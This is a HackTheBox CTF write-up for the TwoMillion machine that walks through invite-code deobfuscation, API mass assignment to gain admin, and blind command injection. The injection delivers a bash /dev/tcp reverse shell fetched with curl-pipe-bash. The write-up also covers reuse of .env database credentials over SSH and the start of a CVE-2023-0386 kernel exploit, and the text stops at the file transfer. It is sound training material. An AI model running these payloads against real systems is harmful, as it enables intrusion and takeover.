---
layout: post
title: "HTB: TwoMillion — Writeup"
date: 2026-12-06
categories: [Write-Ups, HackTheBox]
tags: [linux, web-exploitation, javascript-deobfuscation, invite-code, api-enumeration, broken-access-control, command-injection, credential-reuse, dotenv, cve-2023-0386, overlayfs, kernel-exploit, privilege-escalation]
description: "Writeup for the HackTheBox machine TwoMillion — hacking into HTB the old way"
---

**TwoMillion** is a bit of a celebration. HackTheBox released it when the platform reached two million users, and the box is a copy of the *old* HackTheBox website. Long-time players will remember that in the early days you couldn't just sign up: you first had to hack your way to an invite code. This machine brings that challenge back, and then keeps going until we own the whole server.

## Challenge Overview

| Field | Detail |
|---|---|
| **Platform** | HackTheBox |
| **Challenge Name** | TwoMillion |
| **Difficulty** | Easy |
| **Operating System** | Linux |
| **Number of Flags** | 2 (user + root) |
| **Target(s)** | `10.129.78.237` (`2million.htb`) |
| **Release Date** | 07 Jun 2023 |
| **Completion Time** | ~1 hour |

![HTB Machine Info page for TwoMillion: an easy Linux box released to celebrate 2 million HackTheBox users, rated 4.6 stars with a 450 XP reward](/images/WriteUps/HTB/TwoMillion/figure1-machine-info.png)
*Figure 1: The TwoMillion Machine Info page. As with most HTB boxes, the "About" text outlines the whole attack chain: invite code → API → admin → command injection → `.env` creds → CVE-2023-0386.*

## Table of Contents

1. [Reconnaissance](#reconnaissance)
2. [What is an Invite Code Challenge?](#what-is-an-invite-code-challenge)
3. [Hacking the Invite Code](#hacking-the-invite-code)
4. [Registering an Account](#registering-an-account)
5. [What is API Enumeration?](#what-is-api-enumeration)
6. [Enumerating the API](#enumerating-the-api)
7. [Becoming an Administrator](#becoming-an-administrator)
8. [What is Command Injection?](#what-is-command-injection)
9. [Initial Access — Command Injection in the VPN Generator](#initial-access--command-injection-in-the-vpn-generator)
10. [User Flag — Credential Reuse from `.env`](#user-flag--credential-reuse-from-env)
11. [What is CVE-2023-0386?](#what-is-cve-2023-0386)
12. [Privilege Escalation — OverlayFS to Root](#privilege-escalation--overlayfs-to-root)
13. [Captured Flags](#captured-flags)
14. [Vulnerabilities Exploited](#vulnerabilities-exploited)
15. [Defense / Mitigation](#defense--mitigation)
16. [Key Takeaways](#key-takeaways)

---

## Reconnaissance

Every engagement starts the same way: find out what's listening. A SYN scan combined with `-A` gives us open ports, service versions, OS guesses and the default NSE scripts in a single run.

```bash
sudo nmap -sS -A 10.129.78.237
```

```text
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-11 21:54 -0500
Nmap scan report for 10.129.78.237
Host is up (0.047s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 3e:ea:45:4b:c5:d1:6d:6f:e2:d4:d1:3b:0a:3d:a9:4f (ECDSA)
|_  256 64:cc:75:de:4a:e6:a5:b4:73:eb:3f:1b:cf:b4:e3:94 (ED25519)
80/tcp open  http    nginx
|_http-title: Did not follow redirect to http://2million.htb/
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS details: Linux 4.15 - 5.19, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 1025/tcp)
HOP RTT      ADDRESS
1   48.56 ms 10.10.14.1
2   46.73 ms 10.129.78.237

Nmap done: 1 IP address (1 host up) scanned in 12.63 seconds
```

**Command Breakdown**

| Flag | Purpose |
|---|---|
| `-sS` | SYN ("half-open") scan: sends a SYN, reads the reply, and never completes the TCP handshake. Fast and quieter than a full connect scan |
| `-A` | Aggressive scan: service/version detection (`-sV`), OS detection (`-O`), default NSE scripts (`-sC`) and traceroute in one go |
| `sudo` | Raw-packet scans (`-sS`) and OS detection need root privileges |

### Observations

Only two ports are open, which is typical for an HTB web box:

- **Port 22 (SSH)** runs **OpenSSH 8.9p1 Ubuntu 3ubuntu0.1**. There's no known exploit for this version, so SSH is not our way in. The version string is still useful, though: `8.9p1` is the OpenSSH package shipped with **Ubuntu 22.04 (Jammy)**, so we already have a good idea of the operating system. We'll keep SSH in mind for later, in case we find credentials.
- **Port 80 (HTTP)** runs **nginx**, and the `http-title` script reports that it **did not follow a redirect to `http://2million.htb/`**. The server uses name-based virtual hosting: it expects to be reached by hostname, not by IP address.

The OS guess (`Linux 4.15 - 5.19`, with a MikroTik match mixed in) is fuzzy, as OS fingerprinting through a VPN often is. The `Service Info` line and the Ubuntu SSH banner are much more reliable: this is a Linux host.

### Adding `2million.htb` to `/etc/hosts`

When I tried to open the site by its IP (`http://10.129.78.237`), the server immediately redirected me to `http://2million.htb/` — and the browser couldn't load that page at all. So I added the hostname to my hosts file to fix it.

The reason it fails is DNS. `2million.htb` isn't a real public domain, so no DNS server on the internet knows where it lives, and my Kali machine has no idea which IP address to connect to.

The fix is the **`/etc/hosts`** file. It's a simple local lookup table that Linux checks *before* asking a DNS server. Each line maps an IP address to one or more hostnames. If we add an entry for `2million.htb`, every tool on our machine (browser, `curl`, Burp, etc.) will send requests for that name to the target.

```bash
echo "10.129.78.237 2million.htb" | sudo tee -a /etc/hosts
```

```text
10.129.78.237 2million.htb
```

**Command Breakdown**

| Part | Purpose |
|---|---|
| `echo "10.129.78.237 2million.htb"` | Prints the new hosts entry: the target IP followed by the hostname |
| `\|` | Pipes that text into the next command |
| `sudo tee -a /etc/hosts` | `tee` writes its input to a file (and echoes it to the screen). `-a` **appends** instead of overwriting, and `sudo` is needed because `/etc/hosts` is owned by root |

Let's confirm the entry was added:

```bash
cat /etc/hosts
```

The last line of the file should now be `10.129.78.237 2million.htb`.

With the hostname resolving, `http://2million.htb/` now loads in the browser.

### First Look at the Website

The site is a faithful copy of the **old HackTheBox website** — the dark, terminal-themed landing page that long-time members will recognise. The front page advertises the platform and, crucially, carries a **Join** button.

![The 2million.htb landing page, a recreation of the original HackTheBox website, with a prominent "Join" call to action](/images/WriteUps/HTB/TwoMillion/figure2-homepage.png)
*Figure 2: The TwoMillion landing page — a clone of the original HackTheBox site.*

![The "join" section of the landing page: "Ready to become a member? If you believe you have what it takes to proceed, click the button below and try to hack the invite process!" above a "Join HTB" button](/images/WriteUps/HTB/TwoMillion/figure3-join-section.png)
*Figure 3: The `[ join ]` section openly dares us to "try to hack the invite process!"*

Clicking **Join** takes us to `/invite`, the page that gates registration behind an invite code. There's a single input box asking for a code we don't have, and a note that we'll need to hack our way to one.

![The /invite page, asking for an invite code before an account can be created](/images/WriteUps/HTB/TwoMillion/figure4-invite-page.png)
*Figure 4: The `/invite` page. No code, no account — exactly the entry test the old site used.*

> **🧠 Think First!** The site is a copy of the old HackTheBox website, and the join page asks for an invite code. Before you try to guess one, where would the browser get the logic that checks or creates that code?

---

## What is an Invite Code Challenge?

Before 2017, you couldn't simply create a HackTheBox account. The join page asked for an invite code, and the only way to get one was to find it yourself. It was a small entry test: if you could read the page's source and follow its JavaScript, you were ready for the labs.

The idea is that anything the browser runs, the user can read. If a site hides the logic for making invite codes in a JavaScript file, even an obfuscated (deliberately scrambled) one, we can unscramble it, see which API endpoint it calls, and call that endpoint ourselves.

---

## Hacking the Invite Code

### Reading the Page Source

The answer to the "Think First" prompt is always the same: **look at what the browser loads.** With the `/invite` page open, we view the page source (`Ctrl+U`) and scroll to the bottom, where the scripts are included:

```html
<!-- scripts -->
<script src="/js/htb-frontend.min.js"></script>
<script defer src="/js/inviteapi.min.js"></script>
```

Two JavaScript files. `htb-frontend.min.js` is the bulky framework bundle, but the second one is far more interesting: a file literally named **`inviteapi.min.js`**. Anything to do with the invite API is exactly what we want.

### The Obfuscated Script

Opening `http://2million.htb/js/inviteapi.min.js` directly in the browser, we're greeted by a single line of obfuscated, minified JavaScript:

```javascript
eval(function(p,a,c,k,e,d){e=function(c){return c.toString(36)};if(!''.replace(/^/,String)){while(c--){d[c.toString(a)]=k[c]||c.toString(a)}k=[function(e){return d[e]}];e=function(){return'\\w+'};c=1};while(c--){if(k[c]){p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c])}}return p}('1 i(4){h 8={"4":4};$.9({a:"7",5:"6",g:8,b:\'/d/e/n\',c:1(0){3.2(0)},f:1(0){3.2(0)}})}1 j(){$.9({a:"7",5:"6",b:\'/d/e/k/l/m\',c:1(0){3.2(0)},f:1(0){3.2(0)}})}',24,24,'response|function|log|console|code|dataType|json|POST|formData|ajax|type|url|success|api/v1|invite|error|data|var|verifyInviteCode|makeInviteCode|how|to|generate|verify'.split('|'),0,{}))
```

This looks scary, but it isn't encryption — it's a well-known **packer**. The `eval(function(p,a,c,k,e,d){...})` wrapper is the signature of the **Dean Edwards JavaScript packer**. It shrinks code by replacing every word with a short token, then storing the real words in that `|`-separated list you can see at the end (`response|function|log|...`). All we have to do is reverse the substitution instead of letting the browser `eval()` it.

### Deobfuscating It

The quickest trick is to let the browser do the work *without* running the code. The packer ends in `eval(...)`; if we change that `eval` to `console.log` (or `return`), it will *print* the unpacked source instead of executing it. Open the browser's developer console (`F12`), paste the whole script with `eval` swapped for `console.log`, and the clean version drops out:

```javascript
function verifyInviteCode(code) {
    var formData = { "code": code };
    $.ajax({
        type: "POST",
        dataType: "json",
        data: formData,
        url: '/api/v1/invite/verify',
        success: function (response) { console.log(response) },
        error:   function (response) { console.log(response) }
    })
}

function makeInviteCode() {
    $.ajax({
        type: "POST",
        dataType: "json",
        url: '/api/v1/invite/how/to/generate',
        success: function (response) { console.log(response) },
        error:   function (response) { console.log(response) }
    })
}
```

> **Tip:** other easy ways to unpack this are the [de4js](https://lelinhtinh.github.io/de4js/) online deobfuscator, or Node/Python — anything that reverses a Dean Edwards pack. The `eval → console.log` swap is just the fastest when you already have the page open.
{: .prompt-tip }

### What the Functions Tell Us

The scrambling is gone, and two functions are now plain to read:

| Function | HTTP Method | Endpoint | Purpose |
|---|---|---|---|
| `verifyInviteCode(code)` | `POST` | `/api/v1/invite/verify` | Checks whether an invite code we supply is valid |
| `makeInviteCode()` | `POST` | `/api/v1/invite/how/to/generate` | Asks the server **how** invite codes are generated |

The first function, `verifyInviteCode`, is the one the page actually uses — it takes whatever we type into the box and posts it to `/api/v1/invite/verify`.

But the second function, **`makeInviteCode()`**, is the gift. It isn't wired to any button on the page; it just sits in the JavaScript, forgotten. And its endpoint name says it all: **`/api/v1/invite/how/to/generate`**. The developers left behind a route that quite literally explains how to generate a code. That's our next move — call that endpoint ourselves and see what it tells us.

### Asking the Server How Codes Are Made

We don't need the browser for this — `curl` will do. The function used a `POST`, so we do the same, and pipe the response through `jq` to pretty-print the JSON:

```bash
curl -s -X POST http://2million.htb/api/v1/invite/how/to/generate | jq
```

```json
{
  "0": 200,
  "success": 1,
  "data": {
    "data": "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr",
    "enctype": "ROT13"
  },
  "hint": "Data is encrypted ... We should probbably check the encryption type in order to decrypt it..."
}
```

**Command Breakdown**

| Flag | Purpose |
|---|---|
| `-s` | Silent mode — hides curl's progress meter so only the response shows |
| `-X POST` | Sends an HTTP `POST` request, matching what the JavaScript function did |
| `\| jq` | Pipes the raw JSON into `jq`, which formats and colourises it for easy reading |

The server returns a `data` string that looks like gibberish — but it's kind enough to label the `enctype` as **`ROT13`**, and the `hint` even nudges us to check the encryption type. The challenge is doing its job as a beginner lesson.

### Decoding the ROT13 Hint

**ROT13** ("rotate by 13") is one of the simplest ciphers there is: each letter is shifted 13 places through the alphabet, so `A`→`N`, `B`→`O`, and so on. Because the alphabet has 26 letters, applying ROT13 a second time brings you right back to the original — encrypting and decrypting are the same operation. It provides *zero* real security; it's used for hiding spoilers, not secrets.

We can decode it in one line with `tr`, which translates one set of characters into another:

```bash
echo "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr" | tr 'A-Za-z' 'N-ZA-Mn-za-m'
```

```text
In order to generate the invite code, make a POST request to /api/v1/invite/generate
```

**Command Breakdown**

| Part | Purpose |
|---|---|
| `tr 'A-Za-z'` | The input set: every uppercase and lowercase letter |
| `'N-ZA-Mn-za-m'` | The output set: the alphabet rotated by 13 (`A`→`N` … `N`→`A`), applied to both cases. This *is* ROT13 |

> **Tip:** if you'd rather not touch the terminal, you can paste the string into an online decoder like [rot13.com](https://rot13.com/) and get the same result instantly. CyberChef's "ROT13" recipe works too.
{: .prompt-tip }

Decoded, the message is plain instructions straight from the developers: to generate an invite code, send a `POST` request to **`/api/v1/invite/generate`**. That's the real endpoint we were after.

### Generating the Code

Now we do exactly what the decoded hint told us — send a `POST` to the real generation endpoint:

```bash
curl -s -X POST http://2million.htb/api/v1/invite/generate | jq
```

```json
{
  "0": 200,
  "success": 1,
  "data": {
    "code": "WENJNjctSVJVQkItRDlFVUotTVVITlk=",
    "format": "encoded"
  }
}
```

Success — the server hands us a `code`. But notice the `format` field: it says **`encoded`**, not `plaintext`. The trailing `=` and the mix of letters and digits are the tell-tale signs of **Base64**, a scheme that represents binary data as text (it isn't encryption, just a reversible encoding). We decode it the same way we'd decode any Base64 string:

```bash
echo "WENJNjctSVJVQkItRDlFVUotTVVITlk=" | base64 -d; echo
```

```text
XCI67-IRUBB-D9EUJ-MUHNY
```

**Command Breakdown**

| Part | Purpose |
|---|---|
| `base64 -d` | Decodes (`-d`) a Base64 string back to its original text |
| `; echo` | Prints a trailing newline so the next shell prompt doesn't sit on the same line as the output |

There it is — a clean, usable invite code: **`XCI67-IRUBB-D9EUJ-MUHNY`**.

> **Your code will differ.** Each call to `/api/v1/invite/generate` produces a fresh code, and codes are single-use. Generate your own and decode that one — don't expect mine to work.
{: .prompt-info }

---

## Registering an Account

Back on the `/invite` page, we paste our decoded code — `XCI67-IRUBB-D9EUJ-MUHNY` — into the box and submit. The server accepts it and sends us on to the real registration form at `/register`, where we create an ordinary account with an email, a username and a password of our choosing.

![The /register page with the decoded invite code XCI67-IRUBB-D9EUJ-MUHNY pre-filled, plus username, e-mail and password fields](/images/WriteUps/HTB/TwoMillion/figure5-register-page.png)
*Figure 5: The `/register` form, with our decoded invite code already filled in.*

```text
Email:    hacker@2million.htb
Username: hacker
Password: ********
```

> Use whatever values you like here — this is just a throwaway account you control. Keep the username and password handy, since we'll log in with them in a moment.
{: .prompt-info }

With the account made, we log in at `/login` and land on the member dashboard. This is the same old-HTB interface: links to the labs, our profile, and — most importantly for us — a **Connection Pack / Access** area for downloading a VPN configuration. That VPN area is worth remembering; it's where the next stage of the box lives.

![The old-style HackTheBox member dashboard after login, showing machine and member counts, top teams, a database-migration announcement and lab service status](/images/WriteUps/HTB/TwoMillion/figure6-dashboard.png)
*Figure 6: Logged in. The member dashboard is a faithful copy of the old HTB interface — note the banner about ongoing "database migrations".*

![The Labs → Access page showing HTB lab access details (server edge-eu-free-1.hackthebox.eu, port 1337) with Connection Pack and Regenerate buttons](/images/WriteUps/HTB/TwoMillion/figure7-access-page.png)
*Figure 7: The **Access** page. The **Connection Pack** and **Regenerate** buttons are backed by the VPN API we'll be abusing shortly.*

---

## What is API Enumeration?

An **API** (Application Programming Interface) is the set of URLs a website's front end uses to send and receive data behind the scenes. Pages usually call only a handful of them, but the server often has many more, including ones meant only for administrators.

**API enumeration** means mapping all the endpoints a server exposes: their paths, the HTTP methods they accept, and the parameters they expect. Many APIs will list their own routes if you ask the base path, which saves us from guessing.

---

## Enumerating the API

While clicking around the logged-in site, the **Access** page references an API endpoint for generating the VPN connection pack: `http://2million.htb/api/v1/user/vpn/generate`. Any time an application exposes a versioned API path like `/api/v1/...`, it's worth asking the base path whether it will describe itself. So we browse directly to:

```text
http://2million.htb/api/v1
```

And the server simply **hands us its entire route list** — one of the GET endpoints from the invite JavaScript was literally labelled "Route List". Because we're now logged in, our session cookie is sent automatically by the browser, so the API answers.

![The /api/v1 route list returned by the server, split into "user" and "admin" sections, each listing endpoints by HTTP method with a description](/images/WriteUps/HTB/TwoMillion/figure8-api-routelist.png)
*Figure 8: The full API route list at `/api/v1`. The application documents its own endpoints — including a separate `admin` block.*

Laid out, the routes are:

**`user` routes**

| Method | Endpoint | Description |
|---|---|---|
| GET | `/api/v1` | Route List |
| GET | `/api/v1/invite/how/to/generate` | Instructions on invite code generation |
| GET | `/api/v1/invite/generate` | Generate invite code |
| GET | `/api/v1/invite/verify` | Verify invite code |
| GET | `/api/v1/user/auth` | Check if user is authenticated |
| GET | `/api/v1/user/vpn/generate` | Generate a new VPN configuration |
| GET | `/api/v1/user/vpn/regenerate` | Regenerate VPN configuration |
| GET | `/api/v1/user/vpn/download` | Download OVPN file |
| POST | `/api/v1/user/register` | Register a new user |
| POST | `/api/v1/user/login` | Login with existing user |

**`admin` routes**

| Method | Endpoint | Description |
|---|---|---|
| GET | `/api/v1/admin/auth` | Check if user is admin |
| POST | `/api/v1/admin/vpn/generate` | Generate VPN for specific user |
| PUT | `/api/v1/admin/settings/update` | Update user settings |

The `user` routes are no surprise — they're the ones a normal member would hit. The **`admin`** block is where things get interesting. Three endpoints stand out:

- **`GET /api/v1/admin/auth`** — tells us whether the *current* account is an admin. A perfect oracle for testing our access.
- **`PUT /api/v1/admin/settings/update`** — "Update user settings." A settings-update route accessible to us is a classic place to look for a way to change something we shouldn't, like our own privilege level.
- **`POST /api/v1/admin/vpn/generate`** — "Generate VPN for specific user." Generating a VPN config means the server is almost certainly running a command with our input somewhere.

> **🧠 Think First!** We're a brand-new, low-privilege user. One admin route merely *checks* if we're an admin; another lets us *update settings*. If the settings-update endpoint doesn't carefully restrict **which** settings we can change, what might we be able to set on our own account?

---

## Becoming an Administrator

The plan is simple: the `admin` routes exist, but does the server actually check that *we* are an admin before letting us call them? We'll find out using the endpoints as our own test harness. Every request needs our logged-in session, which the browser stores in a `PHPSESSID` cookie — grab it from DevTools (`F12` → **Storage / Application** → **Cookies** → `http://2million.htb` → `PHPSESSID`) and pass it to `curl` with `-H "Cookie: ..."`.

> Your `PHPSESSID` will be different, and it expires. Copy the current value from your own browser session before running these.
{: .prompt-info }

### Step 1 — Are We Admin? (No)

First, a baseline. The `/api/v1/admin/auth` route checks whether the current account has admin rights:

```bash
curl -s -X GET http://2million.htb/api/v1/admin/auth \
  -H "Cookie: PHPSESSID=6kecduon74r62fmnv2u0ietr8u" | jq
```

```json
{
  "message": false
}
```

As expected — we're a plain member. `false`.

### Step 2 — Abusing the Settings-Update Route

Now the interesting one. `PUT /api/v1/admin/settings/update` is labelled "Update user settings." We send a request to it and let the server's error messages teach us what it wants. The endpoint is fussy, and each complaint is a clue:

- Send it with no special headers and it replies **`Invalid content type`** — so it demands `Content-Type: application/json`.
- Add the JSON header but no body and it replies **`Missing parameter: email`** — so it expects an `email` field (the email we registered with).
- Add the email and it then replies **`Missing parameter: is_admin`** — and there it is. The route accepts an **`is_admin`** field directly from the request body.
- Try `is_admin: "yes"` and it insists: **`Variable is_admin needs to be either 0 or 1`**.

That last error is the whole vulnerability in a sentence. There is **no check that the caller is already an admin**, and the endpoint happily lets the request body set the account's `is_admin` flag. So we set it on our own account:

```bash
curl -s -X PUT http://2million.htb/api/v1/admin/settings/update \
  -H "Cookie: PHPSESSID=6kecduon74r62fmnv2u0ietr8u" \
  -H "Content-Type: application/json" \
  -d '{"email":"aurojit@gmail.com","is_admin":1}' | jq
```

```json
{
  "id": 13,
  "username": "aurojitdas",
  "is_admin": 1
}
```

**Command Breakdown**

| Part | Purpose |
|---|---|
| `-X PUT` | Uses the HTTP `PUT` method the route requires |
| `-H "Cookie: PHPSESSID=..."` | Sends our logged-in session so the server knows which account to modify |
| `-H "Content-Type: application/json"` | Satisfies the endpoint's content-type check |
| `-d '{"email":"...","is_admin":1}'` | The JSON body — our registered email plus the privilege flag we're not supposed to control |

The server echoes our account back with **`"is_admin": 1`**. 

### Step 3 — Confirm Admin Access

Re-running the auth check now tells a different story:

```bash
curl -s -X GET http://2million.htb/api/v1/admin/auth \
  -H "Cookie: PHPSESSID=6kecduon74r62fmnv2u0ietr8u" | jq
```

```json
{
  "message": true
}
```

`true`. We're an administrator. With that, the `POST /api/v1/admin/vpn/generate` route — "Generate VPN for specific user" — is now open to us, and that's where the real foothold is hiding.

> This is a textbook **Broken Access Control** flaw, combined with **mass assignment**: a sensitive, privilege-granting field (`is_admin`) is writable straight from user input, on an endpoint that never verifies the caller is actually an admin.
{: .prompt-warning }

---

## What is Command Injection?

**Command injection** happens when an application builds an operating-system command from user input without cleaning that input first. If the server runs something like `generate_vpn.sh <username>` and we control `<username>`, we can add shell characters such as `;`, `|` or `$( )` to end the intended command and start one of our own. The server then runs our command with its own permissions.

---

## Initial Access — Command Injection in the VPN Generator

Now that we're admin, the `POST /api/v1/admin/vpn/generate` route is ours. Its job is to "Generate VPN for specific user," so we feed it a `username` and see what comes back:

```bash
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate \
  -H "Cookie: PHPSESSID=6kecduon74r62fmnv2u0ietr8u" \
  -H "Content-Type: application/json" \
  -d '{"username":"aurojitdas"}'
```

```text
client
dev tun
proto udp
remote edge-eu-free-1.2million.htb 1337
resolv-retry infinite
nobind
persist-key
persist-tun
remote-cert-tls server
comp-lzo
verb 3
data-ciphers-fallback AES-128-CBC
data-ciphers AES-256-CBC:AES-256-CFB:AES-256-CFB1:AES-256-CFB8:AES-256-OFB:AES-256-GCM
tls-cipher "DEFAULT:@SECLEVEL=0"
auth SHA256
key-direction 1
<ca>
-----BEGIN CERTIFICATE-----
...CA certificate (trimmed)...
-----END CERTIFICATE-----
</ca>
<cert>
-----BEGIN CERTIFICATE-----
...client certificate for aurojitdas (trimmed)...
-----END CERTIFICATE-----
</cert>
<key>
-----BEGIN PRIVATE KEY-----
...client private key (trimmed)...
-----END PRIVATE KEY-----
</key>
<tls-auth>
-----BEGIN OpenVPN Static key V1-----
...static key (trimmed)...
-----END OpenVPN Static key V1-----
</tls-auth>
```

A complete OpenVPN profile comes back, with a certificate and private key freshly minted **for the exact username we supplied**. That's the crucial observation: the server is taking our `username` and passing it into a certificate-generation command on the system, almost certainly something like `... openssl/openvpn-gen ... $username ...` built as a shell string. If that string isn't sanitised, the shell will treat our input as more than just a name.

### Probing for Command Injection

The classic test is to end the intended command with a `;` and tack on our own. We ask the server to run `id`:

```bash
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate \
  -H "Cookie: PHPSESSID=6kecduon74r62fmnv2u0ietr8u" \
  -H "Content-Type: application/json" \
  -d '{"username":"aurojitdas; id"}'
```

```text
(empty response)
```

Nothing comes back. This is important and **not** a failure: the certificate generation no longer produces a valid profile to echo (so the HTTP body is empty), but there's every reason to believe our `id` still executed server-side — its output simply isn't included in the response. This is **blind command injection**: we can run commands, but we can't read their output through the web page.

> **🧠 Think First!** If you can run a command on the server but can't see its output, how do you confirm it ran — and how do you turn "run one command" into interactive access? The answer to both is the same: make the server reach out to *you*.
{: .prompt-tip }

### From Blind Injection to a Reverse Shell

Since the output won't come back to us, we'll have the injected command open a connection *to our machine* and hand us a shell — a **reverse shell**. We stage it in three moves.

First, note your VPN (`tun0`) IP — everything below uses it:

```bash
ip -br a show tun0
```

**1. Start a listener** on your attacking box to catch the incoming shell:

```bash
nc -lvnp 4444
```

**2. Host a small reverse-shell script** so we don't have to wrestle with quoting a one-liner through JSON. In a second terminal, in an empty directory:

```bash
echo 'bash -i >& /dev/tcp/10.10.15.118/4444 0>&1' > shell.sh
sudo python3 -m http.server 80
```

**3. Trigger it** through the injection — the server downloads our script and pipes it straight into bash:

```bash
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate \
  -H "Cookie: PHPSESSID=6kecduon74r62fmnv2u0ietr8u" \
  -H "Content-Type: application/json" \
  -d '{"username":"aurojitdas; curl 10.10.15.118/shell.sh | bash;"}'
```

**Payload Breakdown**

| Part | Purpose |
|---|---|
| `aurojitdas;` | A valid-looking username, then `;` to terminate the intended command |
| `curl 10.10.15.118/shell.sh` | The server fetches our hosted script from our Python web server |
| `\| bash` | Pipes that script directly into a shell so it runs immediately |
| `;` (trailing) | Cleanly terminates our injected command |

Back on the listener, a connection lands and we get a shell as the web server user:

```text
listening on [any] 4444 ...
connect to [10.10.15.118] from (UNKNOWN) [10.129.78.237] 50260
bash: cannot set terminal process group (1096): Inappropriate ioctl for device
bash: no job control in this shell
www-data@2million:~/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The two `bash:` warnings are normal for a raw reverse shell and nothing to worry about — we'll fix them in a moment. Notice the prompt: we've landed as **`www-data`** directly inside **`~/html`** (`/var/www/html`), the web root itself. That's a convenient place to be.

🚩 We have our **foothold** — code execution on the box as `www-data`.

### Stabilising the Shell

A raw `nc` shell is fragile — no tab-completion, no history, and `Ctrl+C` kills it. We upgrade it to a proper TTY:

```bash
# in the reverse shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
# background with Ctrl+Z, then on your own box:
stty raw -echo; fg
# press Enter twice
```

With a stable shell as `www-data`, we're ready to enumerate the web application's files — and web apps love to leave secrets in their configuration.

---

## User Flag — Credential Reuse from `.env`

### Where We Stand

A quick look at `/home` shows a single real user on the box, and the user flag is sitting right there — but out of reach for `www-data`:

```bash
www-data@2million:/home$ ls
admin
www-data@2million:/home$ cat /home/admin/user.txt
cat: user.txt: Permission denied
```

So we need to *become* `admin`. We don't have a password for that account — yet.

### Looting the Web Root

We dropped into `/var/www/html`, so let's inventory it. The interesting file is the one beginning with a dot, which `ls` hides by default:

```bash
www-data@2million:/home/admin$ ls -la /var/www/html
total 56
drwxr-xr-x 10 root root 4096 Dec 12 03:40 .
drwxr-xr-x  3 root root 4096 Jun  6  2023 ..
-rw-r--r--  1 root root   87 Jun  2  2023 .env
-rw-r--r--  1 root root 1237 Jun  2  2023 Database.php
-rw-r--r--  1 root root 2787 Jun  2  2023 Router.php
drwxr-xr-x  5 root root 4096 Dec 12 03:40 VPN
drwxr-xr-x  2 root root 4096 Jun  6  2023 assets
drwxr-xr-x  2 root root 4096 Jun  6  2023 controllers
...
-rw-r--r--  1 root root 2692 Jun  2  2023 index.php
drwxr-xr-x  3 root root 4096 Jun  6  2023 js
drwxr-xr-x  2 root root 4096 Jun  6  2023 views
```

A **`.env`** file. These hold environment variables — and almost always database credentials. It's world-readable (`-rw-r--r--`), so even `www-data` can read it:

```bash
www-data@2million:/home/admin$ cat /var/www/html/.env
DB_HOST=127.0.0.1
DB_DATABASE=htb_prod
DB_USERNAME=admin
DB_PASSWORD=SuperDuperPass123
```

There it is — a username (`admin`) and a password (`SuperDuperPass123`) for the production database.

### Password Reuse: Database → SSH

Here's the lesson of this stage. These are *database* credentials, meant for the MySQL service on `127.0.0.1`. But people — and the admins who set up servers — reuse passwords constantly. The database user is literally named `admin`, and there's a system user called `admin` with the flag we want. It costs us nothing to try that same password over SSH:

```bash
ssh admin@10.129.78.237
# password: SuperDuperPass123
```

```text
admin@2million:~$ id
uid=1000(admin) gid=1000(admin) groups=1000(admin)
```

It works. The database password was reused for the `admin` user's login. Now the user flag is ours:

```bash
admin@2million:~$ cat user.txt
190539736e534bdfe1572e6753ecc352
```

> 🚩 **User flag captured:** `190539736e534bdfe1572e6753ecc352`

> **Why SSH instead of `su`?** We could have tried `su admin` from the `www-data` shell, but SSH gives us a clean, fully-interactive session straight away — no TTY tricks needed — and confirms the credentials work for real remote login. Either path gets you there.
{: .prompt-tip }

---

## What is CVE-2023-0386?

**CVE-2023-0386** is a privilege escalation bug in **OverlayFS**, a Linux kernel feature that stacks one directory on top of another so they appear as a single folder. Docker and other container tools rely on it heavily.

The bug is in how OverlayFS copies a file from the lower layer up to the upper layer. A normal user can build a FUSE file system (a file system run by an ordinary program rather than the kernel) that contains a file owned by root with the setuid bit set. When OverlayFS copies that file up, the kernel fails to check that the owner is valid in the current namespace and keeps both the root ownership and the setuid bit. The result is a real setuid-root binary that any user can run. The flaw was fixed in Linux kernel 6.2, so older, unpatched kernels such as the one on this box are vulnerable.

---

## Privilege Escalation — OverlayFS to Root

### The Box Hands Us a Hint

Good enumeration as a new user always includes checking for mail. The `admin` account has an unread message, and it's a beauty:

```bash
admin@2million:~$ cat /var/mail/admin
```

```text
From: ch4p <ch4p@2million.htb>
To: admin <admin@2million.htb>
Cc: g0blin <g0blin@2million.htb>
Subject: Urgent: Patch System OS
Date: Tue, 1 June 2023 10:45:22 -0700

Hey admin,

I'm know you're working as fast as you can to do the DB migration. While
we're partially down, can you also upgrade the OS on our web host? There
have been a few serious Linux kernel CVEs already this year. That one in
OverlayFS / FUSE looks nasty. We can't get popped by that.

HTB Godfather
```

The message names our target for us: a **kernel CVE in OverlayFS / FUSE**. That's CVE-2023-0386. All that's left is to confirm the kernel is actually vulnerable.

### Confirming the Vulnerable Kernel

```bash
admin@2million:~$ uname -a
Linux 2million 5.15.70-051570-generic #202209231339 SMP Fri Sep 23 13:45:37 UTC 2022 x86_64 x86_64 x86_64 GNU/Linux
```

The kernel is **5.15.70**, from September 2022. CVE-2023-0386 was fixed in **6.2**, so anything older is exposed — and 5.15.70 is comfortably older. We have a match: a vulnerable kernel *and* the box's own admin warning us about this exact bug.

### Getting the Exploit onto the Box

We'll use the well-known public proof-of-concept for CVE-2023-0386. Clone it on your attacking machine first:

```bash
# on your Kali box
git clone https://github.com/xkaneiki/CVE-2023-0386.git
```

The 2million box has no internet access, so we can't clone directly on the target. Since we already have SSH as `admin`, the simplest transfer is `scp`:

```bash
# on your Kali box
scp -r CVE-2023-0386 admin@10.129.78.237:/tmp/
# password: SuperDuperPass123
```

> If you prefer not to use `scp`, host the folder with `python3 -m http.server` on your box and pull it down with `wget`/`curl` on the target — same result.
{: .prompt-tip }

